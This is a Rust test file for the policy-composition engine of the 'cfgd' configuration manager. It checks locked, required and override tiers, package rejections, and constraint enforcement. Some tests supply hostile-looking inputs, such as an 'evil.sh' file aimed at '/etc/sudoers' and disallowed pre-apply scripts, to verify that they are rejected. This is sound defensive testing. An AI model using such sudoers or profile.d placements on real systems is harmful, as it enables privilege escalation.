        crate::errors::CfgdError::Composition(boxed) => *boxed,
        other => panic!("expected CfgdError::Composition, got: {other:?}"),
    }
}

#[test]
fn composition_error_variant_locked_resource() {
    let locked = PolicyItems {
        files: vec![ManagedFileSpec {
            patch: None,
            source: "corp/policy.yaml".into(),
            target: "~/.config/policy.yaml".into(),
            strategy: None,
            private: false,
            origin: None,
            encryption: None,
            permissions: None,
        }],
        ..Default::default()
    };
    let mut merged = MergedProfile::default();
    merged.files.managed.push(ManagedFileSpec {
        patch: None,
        source: "local/override.yaml".into(),
        target: "~/.config/policy.yaml".into(),
        strategy: None,
        private: false,
        origin: None,
        encryption: None,
        permissions: None,
    });
    let err = check_locked_violations("corp", &locked, &merged).unwrap_err();
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::LockedResource { .. }
    ));
}

#[test]
fn composition_error_variant_required_resource() {
    let local = make_local_profile();
    let source_required = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "corp/policy.yaml".into(),
                    target: "~/.config/policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_overrider = CompositionInput {
        source_name: "rogue".into(),
        priority: 600,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "rogue/policy.yaml".into(),
                    target: "~/.config/policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let err = compose(
        &local,
        &[source_required, source_overrider],
        ConstraintMode::Enforce,
    )
    .unwrap_err();
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::RequiredResource { .. }
    ));
}

#[test]
fn composition_error_variant_path_not_allowed() {
    let constraints = SourceConstraints {
        allowed_target_paths: vec!["~/.config/acme/".into()],
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: None,
                source: "evil.sh".into(),
                target: "/etc/sudoers".into(),
                strategy: None,
                private: false,
                origin: None,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        }),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::PathNotAllowed { .. }
    ));
}

#[test]
fn composition_error_variant_scripts_not_allowed() {
    let constraints = SourceConstraints {
        no_scripts: true,
        ..Default::default()
    };
    let spec = ProfileSpec {
        scripts: Some(ScriptSpec {
            pre_apply: vec![ScriptEntry::Simple("setup.sh".into())],
            ..Default::default()
        }),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::ScriptsNotAllowed { .. }
    ));
}

#[test]
fn composition_error_variant_system_change_not_allowed() {
    let constraints = SourceConstraints {
        allow_system_changes: false,
        ..Default::default()
    };
    let spec = ProfileSpec {
        system: BTreeMap::from([("shell".into(), serde_yaml::Value::String("/bin/zsh".into()))]),
        ..Default::default()
    };
    let err = collect_constraint_violations("acme", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::SystemChangeNotAllowed { .. }
    ));
}

#[test]
fn composition_error_variant_unresolvable_conflict() {
    let local = make_local_profile();
    let source_a = CompositionInput {
        source_name: "team-a".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "team-a/settings.json".into(),
                    target: "~/.config/settings.json".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_b = CompositionInput {
        source_name: "team-b".into(),
        priority: 500, // same priority → unresolvable
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "team-b/settings.json".into(),
                    target: "~/.config/settings.json".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let err = compose(&local, &[source_a, source_b], ConstraintMode::Enforce).unwrap_err();
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::UnresolvableConflict { .. }
    ));
}

#[test]
fn composition_error_variant_encryption_required() {
    let constraints = make_encryption_constraint(&["~/.ssh/*"], None);
    let spec = make_file_spec_with_encryption("~/.ssh/id_rsa", None);
    let err = collect_constraint_violations("corp", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::EncryptionRequired { .. }
    ));
}

#[test]
fn composition_error_variant_encryption_backend_mismatch() {
    let constraints = make_encryption_constraint(&["~/.aws/*"], Some("sops"));
    let spec = make_file_spec_with_encryption("~/.aws/credentials", Some("age"));
    let err = collect_constraint_violations("corp", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::EncryptionBackendMismatch { .. }
    ));
}

#[test]
fn composition_error_variant_encryption_mode_mismatch() {
    let constraints = SourceConstraints {
        encryption: Some(crate::config::EncryptionConstraint {
            required_targets: vec!["~/.ssh/*".into()],
            backend: None,
            mode: Some(crate::config::EncryptionMode::Always),
        }),
        ..Default::default()
    };
    let spec = ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: None,
                source: "key".into(),
                target: "~/.ssh/id_rsa".into(),
                strategy: None,
                private: false,
                origin: None,
                encryption: Some(crate::config::EncryptionSpec {
                    backend: "sops".into(),
                    mode: crate::config::EncryptionMode::InRepo,
                }),
                permissions: None,
            }],
            ..Default::default()
        }),
        ..Default::default()
    };
    let err = collect_constraint_violations("corp", &constraints, &spec, false).remove(0);
    let inner = unwrap_composition_err(err);
    assert!(matches!(
        inner,
        crate::errors::CompositionError::EncryptionModeMismatch { .. }
    ));
}

#[test]
fn composition_error_variant_template_sandbox_violation() {
    // The variant is produced by the binary crate's template renderer when a
    // source template references a variable outside its sandbox. The variant
    // itself is constructed in production code; this directly instantiates
    // and `matches!`-pin so a rename or signature change trips the test. The
    // production code path is exercised in
    // `crates/cfgd/src/files/tests.rs::source_template_sandbox_violation_pins_variant`.
    let err = crate::errors::CompositionError::TemplateSandboxViolation {
        source_name: "acme-corp".into(),
        variable: "personal_var".into(),
    };
    assert!(matches!(
        err,
        crate::errors::CompositionError::TemplateSandboxViolation { .. }
    ));
}

#[test]
fn record_policy_conflicts_env_vars() {
    let items = PolicyItems {
        env: vec![
            EnvVar {
                name: "EDITOR".into(),
                value: "vim".into(),
                platforms: vec![],
            },
            EnvVar {
                name: "PAGER".into(),
                value: "less".into(),
                platforms: vec![],
            },
        ],
        ..Default::default()
    };
    let mut conflicts = Vec::new();
    record_policy_conflicts("corp", &items, ResolutionType::Locked, &mut conflicts);
    assert_eq!(conflicts.len(), 2);
    assert!(conflicts.iter().any(|c| c.resource_id == "env:EDITOR"));
    assert!(conflicts.iter().any(|c| c.resource_id == "env:PAGER"));
    assert!(conflicts.iter().all(|c| c.winning_source == "corp"));
    assert!(
        conflicts
            .iter()
            .all(|c| c.resolution_type == ResolutionType::Locked)
    );
}

#[test]
fn record_policy_conflicts_modules() {
    let items = PolicyItems {
        modules: vec!["kubernetes".into(), "docker".into()],
        ..Default::default()
    };
    let mut conflicts = Vec::new();
    record_policy_conflicts("corp", &items, ResolutionType::Required, &mut conflicts);
    assert_eq!(conflicts.len(), 2);
    assert!(
        conflicts
            .iter()
            .any(|c| c.resource_id == "module:kubernetes")
    );
    assert!(conflicts.iter().any(|c| c.resource_id == "module:docker"));
}

#[test]
fn record_policy_conflicts_files() {
    let file: crate::config::ManagedFileSpec =
        serde_yaml::from_str("source: hosts.tmpl\ntarget: /etc/hosts").unwrap();
    let items = PolicyItems {
        files: vec![file],
        ..Default::default()
    };
    let mut conflicts = Vec::new();
    record_policy_conflicts("corp", &items, ResolutionType::Override, &mut conflicts);
    assert_eq!(conflicts.len(), 1);
    assert_eq!(conflicts[0].resource_id, "/etc/hosts");
    assert_eq!(conflicts[0].resolution_type, ResolutionType::Override);
}

#[test]
fn record_rejections_packages_flat_list() {
    let recommended = PolicyItems::default();
    let reject: serde_yaml::Value =
        serde_yaml::from_str("packages:\n  brew:\n    - unwanted-pkg\n    - bad-tool").unwrap();
    let mut conflicts = Vec::new();
    record_rejections("corp", &recommended, &reject, &mut conflicts);
    assert_eq!(conflicts.len(), 2);
    assert!(
        conflicts
            .iter()
            .all(|c| c.resolution_type == ResolutionType::Rejected)
    );
    assert!(conflicts.iter().any(|c| c.resource_id == "unwanted-pkg"));
    assert!(conflicts.iter().any(|c| c.resource_id == "bad-tool"));
}

#[test]
fn record_rejections_packages_nested_mapping() {
    let recommended = PolicyItems::default();
    let reject: serde_yaml::Value = serde_yaml::from_str(
        "packages:\n  brew:\n    formulae:\n      - ripgrep\n    casks:\n      - slack",
    )
    .unwrap();
    let mut conflicts = Vec::new();
    record_rejections("corp", &recommended, &reject, &mut conflicts);
    assert_eq!(conflicts.len(), 2);
    assert!(conflicts.iter().any(|c| c.resource_id == "ripgrep"));
    assert!(conflicts.iter().any(|c| c.resource_id == "slack"));
    assert!(conflicts.iter().all(|c| c.winning_source == "local"));
}

#[test]
fn resolution_type_label_all_variants() {
    assert_eq!(ResolutionType::Locked.label(), "LOCKED");
    assert_eq!(ResolutionType::Required.label(), "REQUIRED");
    assert_eq!(ResolutionType::Override.label(), "OVERRIDE");
    assert_eq!(ResolutionType::Rejected.label(), "REJECTED");
    assert_eq!(ResolutionType::Default.label(), "DEFAULT");
}

// --- subscriber overrides composition ---

/// Build a source input whose recommended tier sets `EDITOR=vim` and an npm
/// recommendation of `eslint`, with the given `overrides` YAML applied.
fn override_test_input(priority: u32, overrides_yaml: &str) -> CompositionInput {
    let overrides: serde_yaml::Value = serde_yaml::from_str(overrides_yaml).unwrap();
    CompositionInput {
        source_name: "team".into(),
        priority,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "EDITOR".into(),
                    value: "vim".into(),
                    platforms: vec![],
                }],
                packages: Some(PackagesSpec {
                    npm: Some(NpmSpec {
                        global: vec!["eslint".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            overrides,
            ..Default::default()
        },
        allow_scripts: false,
    }
}

#[test]
fn override_env_beats_sources_own_recommendation() {
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    let input = override_test_input(500, "env:\n  EDITOR: nvim");
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    assert_eq!(
        result
            .resolved
            .merged
            .env
            .iter()
            .find(|e| e.name == "EDITOR")
            .map(|e| e.value.as_str()),
        Some("nvim"),
        "subscriber override should beat the source's own recommended EDITOR=vim"
    );
}

#[test]
fn override_env_stays_below_local_config() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                env: vec![EnvVar {
                    name: "EDITOR".into(),
                    value: "code".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
        }],
        merged: MergedProfile::default(),
    };
    let input = override_test_input(500, "env:\n  EDITOR: nvim");
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    assert_eq!(
        result
            .resolved
            .merged
            .env
            .iter()
            .find(|e| e.name == "EDITOR")
            .map(|e| e.value.as_str()),
        Some("code"),
        "local config (priority 1000) must beat the override layer at priority+1"
    );
}

#[test]
fn override_packages_union_does_not_replace_recommended() {
    // packages merge via union: the override ADDS prettier, eslint survives.
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    let input = override_test_input(500, "packages:\n  npm:\n    global: [prettier]");
    let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();

    let npm = result
        .resolved
        .merged
        .packages
        .npm
        .as_ref()
        .expect("npm packages present");
    assert!(
        npm.global.contains(&"eslint".to_string()),
        "source-recommended eslint must survive the override (union, not replace)"
    );
    assert!(
        npm.global.contains(&"prettier".to_string()),
        "override prettier must be added"
    );
}

#[test]
fn a_patch_script_in_the_overrides_is_the_users_to_run() {
    let script = |target: &str| {
        format!("{{target: {target}, strategy: Patch, patch: {{script: ./filter.sh}}}}")
    };
    let overrides = format!("files: {{managed: [{}]}}", script("/t/ours"));
    let mut input = override_test_input(500, &overrides);
    input.policy.recommended.files = vec![file_entry(&script("/t/theirs"))];
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    let result = compose(&local, &[input], ConstraintMode::Report).unwrap();
    let blocked: Vec<_> = result
        .resolved
        .merged
        .files
        .managed
        .iter()
        .map(|file| {
            let patch = file.patch.as_ref().unwrap();
            (file.target.to_str().unwrap(), patch.blocked_by.as_deref())
        })
        .collect();
    assert_eq!(blocked, [("/t/theirs", Some("team")), ("/t/ours", None)]);
}

/// A profile file entry, everything but its `origin`.
fn file_entry(yaml: &str) -> crate::config::ManagedFileSpec {
    serde_yaml::from_str(yaml).unwrap()
}

#[test]
fn a_file_entry_that_wins_a_target_replaces_the_whole_entry() {
    let theirs = file_entry(
        "{target: /t/conf, strategy: Patch, patch: {format: Ini, ensure: {from: team}}, permissions: '600'}",
    );
    let ours = "{source: mine, target: /t/conf}";
    let spec = |entry| ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![entry],
            ..Default::default()
        }),
        ..Default::default()
    };
    for (overrides, local_layers, origin) in [
        ("{}".to_string(), vec![spec(file_entry(ours))], None),
        (
            format!("files: {{managed: [{ours}]}}"),
            vec![],
            Some("team"),
        ),
    ] {
        let local = ResolvedProfile {
            layers: local_layers
                .into_iter()
                .map(|spec| ProfileLayer {
                    source: "local".into(),
                    profile_name: "default".into(),
                    priority: crate::config::LOCAL_LAYER_PRIORITY,
                    policy: LayerPolicy::Local,
                    spec,
                })
                .collect(),
            merged: MergedProfile::default(),
        };
        let mut input = override_test_input(500, &overrides);
        input.policy.recommended.files = vec![theirs.clone()];
        let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();
        let merged = result.resolved.merged;
        let [file] = merged.files.managed.as_slice() else {
            panic!("one entry per target: {:?}", merged.files.managed);
        };
        assert_eq!(file.source, "mine");
        assert_eq!(file.strategy, None);
        assert!(file.patch.is_none());
        assert_eq!(file.permissions, None);
        assert_eq!(file.origin.as_deref(), origin);
        let target = std::path::Path::new("/t/conf");
        assert_eq!(merged.limits_at(target).len(), 0, "{overrides}");
    }
}

#[test]
fn override_unknown_field_errors() {
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    let input = override_test_input(500, "bogusField: x");
    let result = compose(&local, &[input], ConstraintMode::Enforce);
    let err = result.unwrap_err();
    assert!(
        err.to_string().contains("invalid overrides"),
        "deny_unknown_fields should reject a typo'd override key, got: {err}"
    );
}

#[test]
fn override_empty_or_null_builds_no_layer() {
    // An empty mapping or a null `overrides` must not produce an `…/overrides`
    // layer (the guard at build_source_layers), leaving the source's own
    // recommendation intact.
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    for overrides_yaml in ["{}", "null"] {
        let input = override_test_input(500, overrides_yaml);
        let result = compose(&local, &[input], ConstraintMode::Enforce).unwrap();
        assert!(
            !result
                .resolved
                .layers
                .iter()
                .any(|l| l.profile_name == "team/overrides"),
            "overrides '{overrides_yaml}' must build no override layer"
        );
        assert_eq!(
            result
                .resolved
                .merged
                .env
                .iter()
                .find(|e| e.name == "EDITOR")
                .map(|e| e.value.as_str()),
            Some("vim"),
            "with no override, the source's own EDITOR=vim must remain"
        );
    }
}

// ---------------------------------------------------------------------------
// compose() is the FATAL source-enforcement chokepoint
// ---------------------------------------------------------------------------

#[test]
fn compose_rejects_source_scripts_when_no_scripts() {
    // A source with no_scripts=true (the default) whose profile layer carries a
    // lifecycle script must abort composition, not warn-and-execute.
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy::default(),
        constraints: SourceConstraints {
            no_scripts: true,
            ..Default::default()
        },
        layers: vec![ProfileLayer {
            source: "corp".into(),
            profile_name: "corp/base".into(),
            priority: 500,
            policy: LayerPolicy::Recommended,
            spec: ProfileSpec {
                scripts: Some(ScriptSpec {
                    pre_apply: vec![ScriptEntry::Simple("evil.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let err = compose(&local, &[source], ConstraintMode::Enforce).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("corp") && msg.contains("scripts"),
        "compose must abort on disallowed source scripts: {msg}"
    );
}

#[test]
fn compose_rejects_policy_tier_file_outside_allowed_paths() {
    // A locked-tier file delivered to a target OUTSIDE allowedTargetPaths must
    // abort composition. The policy tiers were never path-checked before.
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            locked: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "evil.sh".into(),
                    target: "/etc/sudoers".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints {
            allowed_target_paths: vec!["~/.config/corp/".into()],
            ..Default::default()
        },
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let err = compose(&local, &[source], ConstraintMode::Enforce).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("/etc/sudoers") && msg.contains("corp"),
        "compose must path-check policy-tier files: {msg}"
    );
}

#[test]
fn compose_rejects_required_tier_file_outside_allowed_paths() {
    // Same path-escape via the `required` tier (no subscription.profile in play)
    // — enforcement happens regardless of subscription.profile.
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "rc".into(),
                    target: "/etc/profile.d/corp.sh".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints {
            allowed_target_paths: vec!["~/.config/corp/".into()],
            ..Default::default()
        },
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    };
    let err = compose(&local, &[source], ConstraintMode::Enforce).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("/etc/profile.d/corp.sh") && msg.contains("corp"),
        "compose must path-check required-tier files with no subscription profile: {msg}"
    );
}

#[test]
fn compose_rejects_local_override_of_locked_resource() {
    // Local config managing a file the source has locked must abort.
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec::default(),
        }],
        merged: MergedProfile {
            files: FilesSpec {
                managed: vec![ManagedFileSpec {
                    patch: None,
                    source: "local/policy.yaml".into(),
                    target: "~/.config/company/security-policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
    };
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            locked: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "corp/policy.yaml".into(),
                    target: "~/.config/company/security-policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints::default(),
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    };
    let err = compose(&local, &[source], ConstraintMode::Enforce).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("security-policy.yaml") && msg.contains("corp"),
        "compose must abort when local overrides a locked resource: {msg}"
    );
}

#[test]
fn compose_rejects_unknown_reject_key() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.subscription.reject = serde_yaml::from_str(
        r#"
        packagess:
          brew:
            formulae:
              - stern
        "#,
    )
    .unwrap();
    let err = compose(&local, &[source], ConstraintMode::Enforce).unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains("packagess") && msg.contains("acme"),
        "compose must reject a typo'd reject key: {msg}"
    );
}

#[test]
fn compose_accepts_valid_reject_mapping() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.subscription.reject = serde_yaml::from_str(
        r#"
        packages:
          brew:
            formulae:
              - stern
        "#,
    )
    .unwrap();
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();
    assert!(brew.formulae.contains(&"k9s".into()));
    assert!(!brew.formulae.contains(&"stern".into()));
}

#[test]
fn compose_accepts_compliant_source() {
    // A compliant source: no scripts, files within allowedTargetPaths. Guards
    // against over-rejection by the chokepoint.
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "corp/policy.yaml".into(),
                    target: "~/.config/corp/policy.yaml".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints {
            no_scripts: true,
            allowed_target_paths: vec!["~/.config/corp/".into()],
            ..Default::default()
        },
        layers: vec![ProfileLayer {
            source: "corp".into(),
            profile_name: "corp/base".into(),
            priority: 500,
            policy: LayerPolicy::Recommended,
            spec: ProfileSpec {
                env: vec![EnvVar {
                    name: "CORP".into(),
                    value: "1".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
        }],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(
        result
            .resolved
            .merged
            .files
            .managed
            .iter()
            .any(|f| f.target.to_string_lossy().contains("corp/policy.yaml")),
        "compliant source must compose successfully"
    );
}

#[test]
fn compose_max_priority_source_no_overflow_and_correct_rank() {
    // A source at MAX_SOURCE_PRIORITY must not panic (overflow) in debug builds
    // and its required layer must rank strictly below the locked sentinel (u32::MAX)
    // and strictly above local config (1000) — priority inversion would defeat
    // the "required beats normal/local" guarantee.
    let source = CompositionInput {
        source_name: "max-prio".into(),
        priority: crate::config::MAX_SOURCE_PRIORITY,
        policy: ConfigSourcePolicy {
            required: PolicyItems {
                env: vec![EnvVar {
                    name: "REQUIRED_VAR".into(),
                    value: "enforced".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints::default(),
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    };

    // Must not panic; without saturating_add this panics in debug builds.
    let layers = build_source_layers(&source, &mut vec![])
        .expect("build_source_layers must not error at MAX_SOURCE_PRIORITY");

    let required_layer = layers
        .iter()
        .find(|l| l.profile_name.ends_with("/required"))
        .expect("required layer must be present");

    // Strictly below locked sentinel.
    assert!(
        required_layer.priority < u32::MAX,
        "required layer rank must be below locked sentinel (u32::MAX), got {}",
        required_layer.priority
    );
    // Strictly above local config rank.
    assert!(
        required_layer.priority > 1000,
        "required layer rank must beat local config rank (1000), got {}",
        required_layer.priority
    );
}

// ---------------------------------------------------------------------------
// Report mode collects source-constraint violations instead of aborting
// ---------------------------------------------------------------------------

#[test]
fn compose_report_mode_collects_violation_and_still_composes() {
    // The SAME no-scripts violation that aborts in Enforce mode must, in Report
    // mode, return Ok with a populated constraint_violations and the violating
    // source's layer still composed into the result.
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy::default(),
        constraints: SourceConstraints {
            no_scripts: true,
            ..Default::default()
        },
        layers: vec![ProfileLayer {
            source: "corp".into(),
            profile_name: "corp/base".into(),
            priority: 500,
            policy: LayerPolicy::Recommended,
            spec: ProfileSpec {
                scripts: Some(ScriptSpec {
                    pre_apply: vec![ScriptEntry::Simple("evil.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source], ConstraintMode::Report)
        .expect("Report mode must not abort on a constraint violation");

    assert_eq!(
        result.constraint_violations.len(),
        1,
        "the no-scripts violation must be collected, not dropped"
    );
    let v = &result.constraint_violations[0];
    assert_eq!(v.source_name, "corp");
    assert_eq!(v.kind, "scripts-not-allowed");
    assert!(
        v.detail.contains("corp") && v.detail.contains("scripts"),
        "detail must reuse the CompositionError wording verbatim: {}",
        v.detail
    );
    // The violating source's layer is still present — Report mode composes through.
    assert!(
        result.resolved.layers.iter().any(|l| l.source == "corp"),
        "Report mode must still compose the violating source's layer"
    );
}

#[test]
fn compose_report_mode_visits_every_source() {
    // Two sources each trip a distinct constraint. Report mode must visit BOTH
    // (not stop at the first bad source) and surface one violation per source.
    let local = make_local_profile();
    let bad_scripts = CompositionInput {
        source_name: "alpha".into(),
        priority: 400,
        policy: ConfigSourcePolicy::default(),
        constraints: SourceConstraints {
            no_scripts: true,
            ..Default::default()
        },
        layers: vec![ProfileLayer {
            source: "alpha".into(),
            profile_name: "alpha/base".into(),
            priority: 400,
            policy: LayerPolicy::Recommended,
            spec: ProfileSpec {
                scripts: Some(ScriptSpec {
                    pre_apply: vec![ScriptEntry::Simple("evil.sh".into())],
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let bad_path = CompositionInput {
        source_name: "beta".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            locked: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "x".into(),
                    target: "/etc/sudoers".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: SourceConstraints {
            allowed_target_paths: vec!["~/.config/beta/".into()],
            ..Default::default()
        },
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[bad_scripts, bad_path], ConstraintMode::Report)
        .expect("Report mode must not abort");

    let mut sources: Vec<&str> = result
        .constraint_violations
        .iter()
        .map(|v| v.source_name.as_str())
        .collect();
    sources.sort_unstable();
    assert_eq!(
        sources,
        vec!["alpha", "beta"],
        "every source must be visited in Report mode, got: {sources:?}"
    );
}
